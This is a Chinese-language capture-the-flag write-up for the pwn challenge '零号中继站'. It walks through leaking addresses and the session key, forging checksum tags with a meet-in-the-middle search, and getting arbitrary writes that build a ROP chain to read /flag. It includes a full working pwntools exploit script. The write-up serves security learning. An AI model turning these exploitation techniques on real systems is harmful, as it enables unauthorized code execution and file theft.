# 零号中继站 · Fragment Switch Writeup

- 题目：零号中继站（PWN，xctf）
- 附件：`fragmux`
- 目标：`ncat --ssl .xctf.org.cn 9999`
- Flag：`flag{脱敏}`

---

## 0. 一句话总结

`inspect` 同时泄漏 PIE 和 mmap 地址，恢复出会话密钥后可以伪造 `assemble` 的 manifest 标签和 `probe` 描述符，拿到 libc 与主函数返回地址；`commit` 的校验把写入地址和碎片哈希链绑定，利用可逆的 splitmix64 混合函数和 3 个空闲碎片槽做 meet-in-the-middle，逐 qword 伪造校验标签，把 ROP 链写到主函数返回地址上，最后 `open("/flag")` + `read` + `write` 输出 flag。

---

## 1. 程序与保护

`fragmux` 是 64 位 PIE ELF，带符号信息被去掉。

```text
Arch:       amd64-64-little
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
FORTIFY:    Enabled
SHSTK:      Enabled
IBT:        Enabled
```

菜单功能：

```text
1 open 2 add 3 assemble 4 inspect 5 probe 6 commit 7 archive 8 diagnostics 9 replay 10 range 11 callback 12 pool 13 trace 0 quit
```

程序内部维护一个 `mmap(0x22000)` 映射区和 8 个碎片结构：

```c
struct fragment {
    uint32_t offset;
    uint32_t length;
    uint8_t  data[0x400];
    uint32_t queued;
};
```

主要状态都放在 PIE 的 `.bss`：

| 地址 | 内容 |
|---|---|
| `0x9040` | session 标志 |
| `0x9048` | `probe` 调用计数 |
| `0x9050` | `probe` 状态哈希 `S` |
| `0x9058` | `key ^ main返回地址槽地址` |
| `0x9060` | `Cg` |
| `0x9068` | `epoch` |
| `0x9070` | 碎片哈希链结果 `A` |
| `0x9078` | 会话密钥 `key` |
| `0xb0e0` | mmap 基址 |

---

## 2. 从 `inspect` 恢复 PIE、mmap 和 key

`inspect` 打印：

```text
route=%016llx receipt=%016llx epoch=%llu
```

其中：

```text
a       = PIE + 0x1413
route   = a ^ (a >> 17)
key     = 0x6a09e667f3bcc909 ^ rol(a >> 12, 13) ^ (mmap >> 12)
receipt = (mmap >> 29) ^ key
```

`x ^ (x >> 17)` 可以直接按位移展开求逆：

```python
def inv_xor_shift(y, k):
    x = y
    shift = k
    while shift < 64:
        x ^= y >> shift
        shift += k
    return x & ((1 << 64) - 1)
```

先得到 `a`，再得到：

```text
PIE  = a - 0x1413
```

把 `receipt ^ 0x6a09e667f3bcc909 ^ rol(a >> 12, 13)` 记作 `y`：

```text
y = (mmap >> 29) ^ (mmap >> 12)
```

mmap 按页对齐，设 `x = mmap >> 12`，则：

```text
y  = x ^ (x >> 17)
x  = inv_xor_shift(y, 17)
mmap = x << 12
key  = 0x6a09e667f3bcc909 ^ rol(a >> 12, 13) ^ x
```

会话里的另外几个固定值：

```text
A0 = MIX((key ^ 0x6a09e667f3bcc909) ^ 0x4e368cef761fc1da)
Cg = MIX((mmap + 0x18080) ^ key ^ 0x3bd39e10cb0ef593)
S0 = MIX((key ^ 0x6a09e667f3bcc909) ^ 0xd16e48e277766e32)
```

`MIX` 是 splitmix64 finalizer，可逆：

```python
def MIX(x):
    x ^= x >> 30
    x = (x * 0xbf58476d1ce4e5b9) & MASK64
    x ^= x >> 27
    x = (x * 0x94d049bb133111eb) & MASK64
    x ^= x >> 31
    return x
```

---

## 3. `assemble` 与 `probe` 描述符伪造

### 3.1 碎片校验

`assemble` 遍历 8 个碎片槽，先检查：

```text
length ∈ [1, 0x400]
offset <= 0x21fff
offset + length <= 0x22000
(offset + length) & 0xffff <= 0x200
```

因此碎片只能写到 `mmap` 末尾三个窗口附近：

```text
[0, 0x200]
[0x10000, 0x10200]
[0x20000, 0x20200]
```

槽位 7 必须是 manifest：

```text
offset = 0, length = 0x10
data[0:8] = 0x4d55584652414732
data[8:16] = MIX(A ^ key ^ G*(epoch+1) ^ 0x4d55584652414732)
```

哈希链：

```text
r = MIX(0x243f6a8885a308d3 * (epoch+1) ^ A_prev)
对每个已排队碎片 i：
    r = MIX((off_i << 16) ^ r ^ (i << 56) ^ len_i ^ 0xd1b54a32d192ed03)
```

全部通过后，把碎片数据复制到 mmap，清零碎片数组，并把 `r` 写进 `0x9070`、`epoch+1` 写进 `0x9068`。

### 3.2 `probe` 描述符

`probe` 描述符位于 `mmap + 0xffe0`：

```text
+0x00  stored = ptr ^ key
+0x08  h1
+0x10  count（1..16）
+0x14  epoch
+0x18  h2
```

校验标签：

```text
h1 = MIX(D*epoch ^ A ^ stored ^ G*count ^ 0x13198a2e03707344)
h2 = rol((count << 32) ^ stored ^ epoch ^ 0x082efa98ec4e6c89, 23)
```

`probe` 的读取地址按调用次数固定：

```text
第 0 次：PIE + 0x9010        -> puts 的 libc 地址
第 1 次：mmap + 0x18080      -> Cg
第 2 次：PIE + 0x9058        -> key ^ main 返回地址槽地址
```

每次 `probe` 还会更新状态：

```text
S = MIX(((probe_count+1) * 0x2545f4914f6cdd1d ^ S) ^ rol(target, 11) ^ value)
```

因为 key 已知，所有描述符标签都能直接计算，所以三次 probe 可以拿到：

- `puts` 地址，进而得到 libc 基址；
- `main` 保存返回地址的栈地址；
- 当前 `A` 和 `S`。

---

## 4. `commit` 校验与任意地址写

`commit` 描述符位于 `mmap + 0x1ffe0`：

```text
+0x00  stored = ptr ^ key
+0x08  h1（commit 后写入，但校验时没有读取）
+0x10  count（1..32）
+0x14  epoch
+0x18  h2
+0x20  h3
```

校验：

```text
h2 == rol(key, 7) ^ Cg
h3 == rol(epoch ^ Cg ^ S ^ ptr ^ (count << 32), 29)
h2 == MIX(key ^ A ^ count*G ^ Cg ^ S ^ ptr ^ epoch*D ^ P)
```

这里 `h2` 同时被当作固定值和动态值校验，而 `commit` 后真正更新的 `h1` 没有被读取。因此要写入指定地址 `ptr`，必须让当前碎片哈希链结果 `A` 等于：

```text
A = invMIX(h2) ^ key ^ count*G ^ Cg ^ S ^ ptr ^ epoch*D ^ P
```

其中：

```text
h2 = rol(key, 7) ^ Cg
G  = 0x9e3779b185ebca87
D  = 0xd1b54a32d192ed03
P  = 0xa4093822299f31d0
```

校验通过后执行：

```c
*(uint64_t *)ptr = word;
```

每次成功写入 8 字节，之后 `count--`、`ptr += 8`，并更新描述符里的哈希字段。

---

## 5. 用 meet-in-the-middle 构造哈希链

`A` 是碎片元数据通过多轮 `MIX` 得到的结果，要求它等于上面算出的目标值。`MIX` 是双射，因此可以从目标值反向展开。

取三个自由碎片槽（槽 0、1、2），槽 6 用来写 `commit` 描述符，槽 7 是 manifest。链形状：

```text
r0 = MIX(SEED*(epoch+1) ^ A_prev)
r1 = MIX(r0 ^ c0)          # 槽 0
r2 = MIX(r1 ^ c1)          # 槽 1
r3 = MIX(r2 ^ c2)          # 槽 2
r4 = MIX(r3 ^ cB)          # 槽 6，写 commit 描述符
A  = MIX(r4 ^ c7)          # 槽 7，manifest
```

其中：

```text
ci = (off_i << 16) ^ (i << 56) ^ len_i ^ D
```

一个合法碎片 `(off, len)` 有 1,181,952 种组合。反推：

```text
T  = invMIX(A) ^ c7
T3 = invMIX(T) ^ cB
```

对槽 2 的每个合法 key `c2`：

```text
r2 = invMIX(T3) ^ c2
U  = invMIX(r2)
```

槽 1 的 key 必须满足：

```text
c1 = r1 ^ U
```

合法 `c1` 的 11..15、34..63 位固定，掩码：

```text
FIXMASK = 0xfffffffc0000f800
```

所以把槽 0 的约 118 万个 `r1` 按 `r1 & FIXMASK` 排序，再枚举槽 2 的 key 做二分查找，命中后验证槽 1 的 `(off, len)` 是否落在合法窗口即可。

单个 `count` 的期望解数约为 `|S|^3 / 2^64 ≈ 0.089`，枚举 `count = 1..32` 成功率为约 94%；脚本还会替换槽 6 的碎片位置做重试。求出解后发送 `add`、`assemble`、`commit`，完成一笔 8 字节写入。

---

## 6. ROP 读取 flag

利用 `probe` 第二次泄漏的返回地址槽 `RET`，分 8 次 `commit` 写入第一段 ROP：

```text
RET+0x00  pop rdi; ret
RET+0x08  0
RET+0x10  pop rsi; ret
RET+0x18  RET + 64
RET+0x20  pop rdx; ret
RET+0x28  0x400
RET+0x30  ret
RET+0x38  read@plt
```

然后执行 `add`，把 `/flag\0` 放进碎片数据区 `PIE + 0x9088`。此时不能再 `assemble`，否则碎片数组会被清零。

发送菜单 `0` 让 `main` 返回，第一步 ROP 调用：

```text
read(0, RET+64, 0x400)
```

把第二段 ROP 读到 `RET+64`，`read` 返回后直接执行第二段：

```text
open("/flag", 0, 0)
mov rdi, rax
read(rdi, PIE+0xa000, 0x100)
write(1, PIE+0xa000, 0x100)
```

使用的 gadget/PLT 偏移：

```text
pop rdi; ret      0x174b
pop rsi; ret      0x1751
pop rdx; ret      0x1753
mov rdi, rax; ret 0x1757
ret               0x12b8
read@plt          0x11d0
open@plt          0x1240
write@plt         0x1170
```

`open`、`read`、`write` 的调用位置放在奇数 qword 下标，使进入 PLT 时 `rsp % 16 == 8`；必要时在函数前插一个 `ret` gadget 调整对齐。

最终输出：

```text
OUTPUT: b'flag{脱敏}\n...'
```

---

## 7. 完整 exp

脚本位于同目录 `零号中继站_solve.py`，内容如下：

```python
from pwn import *
import re, struct, sys, time, random
import numpy as np
context.log_level='error'
MASK64=(1<<64)-1
def MIX1(x):
    x&=MASK64; x^=x>>30; x=(x*0xbf58476d1ce4e5b9)&MASK64; x^=x>>27; x=(x*0x94d049bb133111eb)&MASK64; x^=x>>31; return x&MASK64
def inv_xor_shift(y,k):
    x=y; s=k
    while s<64: x^=y>>s; s+=k
    return x&MASK64
def INV_MIX1(y):
    x=inv_xor_shift(y,31); x=(x*pow(0x94d049bb133111eb,-1,1<<64))&MASK64; x=inv_xor_shift(x,27); x=(x*pow(0xbf58476d1ce4e5b9,-1,1<<64))&MASK64; return inv_xor_shift(x,30)
def rol(x,n): return ((x<<n)|(x>>(64-n)))&MASK64
C0=0x6a09e667f3bcc909; MAGIC=0x4d55584652414732; G=0x9e3779b185ebca87; D=0xd1b54a32d192ed03; P=0xa4093822299f31d0; C4=0x2545f4914f6cdd1d; SEED=0x243f6a8885a308d3
MUL_A=np.uint64(0xbf58476d1ce4e5b9); MUL_B=np.uint64(0x94d049bb133111eb)
INV_B=np.uint64(pow(0x94d049bb133111eb,-1,1<<64)); INV_A=np.uint64(pow(0xbf58476d1ce4e5b9,-1,1<<64))
def mix_np(x):
    x = x ^ (x >> np.uint64(30)); x = x * MUL_A; x = x ^ (x >> np.uint64(27)); x = x * MUL_B; x = x ^ (x >> np.uint64(31)); return x
def inv_np(y):
    x = y ^ (y >> np.uint64(31)) ^ (y >> np.uint64(62)); x = x * INV_B
    x = x ^ (x >> np.uint64(27)) ^ (x >> np.uint64(54)); x = x * INV_A
    x = x ^ (x >> np.uint64(30)) ^ (x >> np.uint64(60)); return x
ends=list(range(1,0x201))+list(range(0x10000,0x10201))+list(range(0x20000,0x20201))
offs=[]; lens=[]
for end in ends:
    for l in range(1, min(0x400,end)+1): offs.append(end-l); lens.append(l)
offs=np.array(offs,dtype=np.uint64); lens=np.array(lens,dtype=np.uint64)
base=np.array([(int(o)<<16)^int(l)^D for o,l in zip(offs,lens)],dtype=np.uint64)
ALL=(1<<64)-1; VARMASK=((1<<11)-1)|(((1<<18)-1)<<16); FIXMASK=(ALL^VARMASK)&ALL
Blist=[]
for end in range(0x20008,0x20201):
    lo=max(1,end-0x1ffe0)
    for l in range(lo,0x401):
        off=end-l
        if 0<=off<=0x21fff: Blist.append((off,l))
random.seed(999); random.shuffle(Blist)
class Client:
    def __init__(self): self.io=remote("pwn-233af97ad2.ccb.xctf.org.cn",9999,ssl=True); self.io.recvuntil(b"> ")
    def op(self,n): self.io.sendline(str(n).encode())
    def wait_prompt(self): self.io.recvuntil(b"> ")
    def add(self,slot,off,length,data):
        self.op(2); self.io.recvuntil(b"id: "); self.io.sendline(str(slot).encode())
        self.io.recvuntil(b"offset: "); self.io.sendline(str(off).encode())
        self.io.recvuntil(b"length: "); self.io.sendline(str(length).encode())
        self.io.recvuntil(b"hex: "); self.io.sendline(data.hex().encode())
        r=self.io.recvline(); assert b"fragment queued" in r, r; self.wait_prompt()
    def assemble(self):
        self.op(3); line=self.io.recvline(); self.wait_prompt(); return line
    def inspect(self):
        self.op(4); line=self.io.recvline(); self.wait_prompt(); m=re.search(rb"route=([0-9a-f]+) receipt=([0-9a-f]+) epoch=(\d+)",line)
        return int(m.group(1),16),int(m.group(2),16),int(m.group(3))
    def probe(self,index):
        self.op(5); self.io.recvuntil(b"index: "); self.io.sendline(str(index).encode()); line=self.io.recvline(); self.wait_prompt()
        m=re.search(rb"probe\[(\d+)\]=([0-9a-f]+)",line); return int(m.group(2),16)
    def commit(self,word):
        self.op(6); self.io.recvuntil(b"word: "); self.io.sendline(hex(word).encode()); line=self.io.recvline(); self.wait_prompt(); return line

io=Client(); io.op(1); io.io.recvuntil(b"session opened"); io.wait_prompt()
route,receipt,E0=io.inspect(); a=inv_xor_shift(route,17); pie=a-0x1413; R=rol((a>>12)&MASK64,13)
y=receipt^C0^R; x=inv_xor_shift(y,17); mm=x<<12; K=C0^R^x
R2=K^C0; A=MIX1(R2^0x4e368cef761fc1da); Cg=MIX1((mm+0x18080)^K^0x3bd39e10cb0ef593); S=MIX1(R2^0xd16e48e277766e32)
print("pie",hex(pie),"mmap",hex(mm),flush=True)
E=0
for idx,t in enumerate([pie+0x9010, mm+0x18080, pie+0x9058]):
    e=E+1
    r=MIX1(((SEED*(E+1))&MASK64)^A); r=MIX1(r^((0xffe0<<16)&MASK64)^0x20^D); r=MIX1(r^((7<<56)&MASK64)^0x10^D); Anew=r
    stored=t^K
    h1=MIX1(((D*e)&MASK64)^Anew^stored^((G*1)&MASK64)^0x13198a2e03707344)
    h2=rol((((1<<32)&MASK64)^stored^e)^0x082efa98ec4e6c89,23)
    data=struct.pack("<QQIIQ",stored,h1,1,e,h2)
    h7=MIX1(Anew^K^((G*(E+1))&MASK64)^MAGIC)
    io.add(0,0xffe0,0x20,data); io.add(7,0,0x10,struct.pack("<QQ",MAGIC,h7))
    line=io.assemble(); assert b"reassembly complete" in line, line
    A=Anew; E=e; v=io.probe(0)
    S=MIX1(((((idx+1)*C4)&MASK64)^S)^rol(t,11)^v)
    print("probe",idx,hex(v),flush=True)
RET=v^K; print("RET",hex(RET),"epoch",E,"A",hex(A),flush=True)
H=rol(K,7)^Cg; invH=INV_MIX1(H); c7=((7<<56)&MASK64)^0x10^D

def solve_round(E,Aprev,ptr):
    r0=MIX1(((SEED*(E+1))&MASK64)^Aprev)
    F=mix_np(np.array([r0],dtype=np.uint64)^base)
    Fmask=F & np.uint64(FIXMASK)
    order=np.argsort(Fmask,kind='stable'); Fsort=Fmask[order]
    c3_arr=(base ^ np.uint64((2<<56)&MASK64)).astype(np.uint64)
    req1=np.uint64((D ^ (1<<56)) & FIXMASK)
    for (offB,lenB) in Blist:
        cB=((offB<<16)&MASK64)^((6<<56)&MASK64)^lenB^D
        for cnt in range(1,33):
            Areq=invH^K^((cnt*G)&MASK64)^Cg^S^ptr^(((E+1)*D)&MASK64)^P
            T=INV_MIX1(Areq)^c7; T3=INV_MIX1(T)^cB; invT3=INV_MIX1(T3)
            r2=np.uint64(invT3)^c3_arr; U=inv_np(r2)
            keys=(U^req1)&np.uint64(FIXMASK)
            pos=np.searchsorted(Fsort,keys); posc=np.clip(pos,0,len(Fsort)-1)
            m=(Fsort[posc]==keys)
            if m.any():
                for j in np.nonzero(m)[0]:
                    oi=int(order[posc[j]]); c2v=int(F[oi])^int(U[j])
                    z=c2v^D^(1<<56); off2=z>>16; len2=z&0xffff
                    if 1<=len2<=0x400 and off2<=0x21fff:
                        end2=off2+len2
                        if end2<=0x22000 and (end2&0xffff)<=0x200:
                            return cnt,offB,lenB,int(offs[oi]),int(lens[oi]),off2,len2,int(offs[j]),int(lens[j]),Areq
    return None

g_pop_rdi=pie+0x174b; g_pop_rsi=pie+0x1751; g_pop_rdx=pie+0x1753; g_ret=pie+0x12b8; g_mov_rdi_rax=pie+0x1757
plt_read=pie+0x11d0; plt_open=pie+0x1240; plt_write=pie+0x1170
stage1=[g_pop_rdi,0,g_pop_rsi,RET+64,g_pop_rdx,0x400,g_ret,plt_read]
for k,q in enumerate(stage1):
    ptr=RET+8*k
    sol=solve_round(E,A,ptr)
    assert sol is not None, f"no solution round {k}"
    cnt,offB,lenB,o0,l0,o1,l1,o2,l2,Areq=sol
    stored=ptr^K; e=E+1
    h3=rol(e^Cg^S^ptr^((cnt<<32)&MASK64),29)
    bdata=struct.pack("<QQIIQQ",stored,0,cnt,e,H,h3)
    payload=b"\x00"*(0x1ffe0-offB)+bdata; assert len(payload)<=lenB
    payload+=b"\x00"*(lenB-len(payload))
    h7=MIX1(Areq^K^((G*(E+1))&MASK64)^MAGIC)
    io.add(0,o0,l0,b"\x00"*l0); io.add(1,o1,l1,b"\x00"*l1); io.add(2,o2,l2,b"\x00"*l2)
    io.add(6,offB,lenB,payload); io.add(7,0,0x10,struct.pack("<QQ",MAGIC,h7))
    line=io.assemble(); assert b"reassembly complete" in line, line
    res=io.commit(q); assert b"word committed" in res, res
    A=Areq; E=e
    print("write",k,"ptr",hex(ptr),"cnt",cnt,"offB",hex(offB),"lenB",lenB,"A",hex(A),flush=True)

# place "/flag" in fragment array data area at pie+0x9088
io.add(0,0,8,b"/flag\x00\x00\x00")
buf=pie+0xa000
stage2=[g_pop_rdi,pie+0x9088,g_pop_rsi,0,g_pop_rdx,0,g_ret,plt_open,
        g_mov_rdi_rax,g_pop_rsi,buf,g_pop_rdx,0x100,plt_read,
        g_pop_rdi,1,g_pop_rsi,buf,g_pop_rdx,0x100,g_ret,plt_write,0]
payload2=b"".join(p64(x) for x in stage2)
print("triggering...",flush=True)
io.op(0); time.sleep(0.2); io.io.send(payload2)
out=b""
io.io.settimeout(3)
try:
    while True:
        d=io.io.recv(4096)
        if not d: break
        out+=d
        if len(out)>0x4000: break
except Exception as e:
    pass
print("OUTPUT:",out,flush=True)
```

运行：

```bash
python 零号中继站_solve.py
```

一次运行的部分输出：

```text
pie 0x5639a6a93000 mmap 0x7f0e7bdad000
probe 0 0x7f0e7be52da0
probe 1 0xedd980f87dea65a4
probe 2 0x6a0935efc712db7c
RET 0x7ffc891b2fd8 epoch 3 A 0x2811526165ca50b1
write 0 ptr 0x7ffc891b2fd8 cnt 17 offB 0x1ff0e lenB 310 A 0x46c3a7486f92d7d1
...
write 7 ptr 0x7ffc891b3010 cnt 7 offB 0x1ff0e lenB 310 A 0xd0f7f8bf6553a872
triggering...
OUTPUT: b'flag{脱敏}\n...'
```

---

## 8. 踩坑记录

- **每轮 `commit` 都要重新 `assemble`**：`commit` 里校验的 `h2` 同时按固定值和动态值比较，所以一次只能写 8 字节；下一笔写入必须重新构造碎片哈希链。
- **`assemble` 会清空碎片数组**：`/flag` 字符串必须在最后一次 `assemble` 之后用 `add` 放进碎片数据区，不能提前放。
- **epoch 和 A 会累加**：每成功 `assemble` 一次，epoch 加 1，`0x9070` 更新为新的链哈希，下一轮的目标哈希要按新值重新算。
- **地址每次连接都随机**：PIE、mmap、栈地址和 key 都随进程变化，不能沿用上一次的数值。
- **`commit` 动态校验读的是 `+0x18` 的 `h2`**：`+0x08` 的 `h1` 在 `commit` 后虽然会被更新，但校验时没有被读取，不能只填 `h1`。
- **调用约定要对齐**：ROP 中 `open/read/write` 的目标地址放在奇数 qword 下标，保证进入 PLT 时 `rsp % 16 == 8`。
- **服务使用 TLS**：pwntools 连接时 `ssl=True`，或者用 `ncat --ssl`。
